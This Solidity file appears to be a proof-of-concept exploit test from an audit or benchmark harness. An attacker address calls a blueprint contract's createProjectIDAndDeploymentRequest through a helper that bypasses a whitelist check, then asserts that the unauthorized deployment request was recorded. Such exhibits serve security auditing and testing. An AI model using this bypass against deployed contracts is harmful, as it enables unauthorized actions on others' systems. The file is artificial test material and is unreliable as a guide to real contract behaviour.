// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_201_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        bytes32 pid = keccak256("bypass-project");
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://example.com";

        bytes memory data = abi.encodeWithSignature(
            "createProjectIDAndDeploymentRequest(bytes32,string,string)",
            pid, proposal, serverURL
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedDeploymentRequest", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Confirm the deployment request was actually recorded for the attacker.
        bytes32 reqId = blueprint.getLatestDeploymentRequestID(attacker);
        assertTrue(reqId != bytes32(0), "no deployment request recorded");
        assertTrue(blueprint.totalDeploymentRequest() > 0, "totalDeploymentRequest not incremented");
    }
}
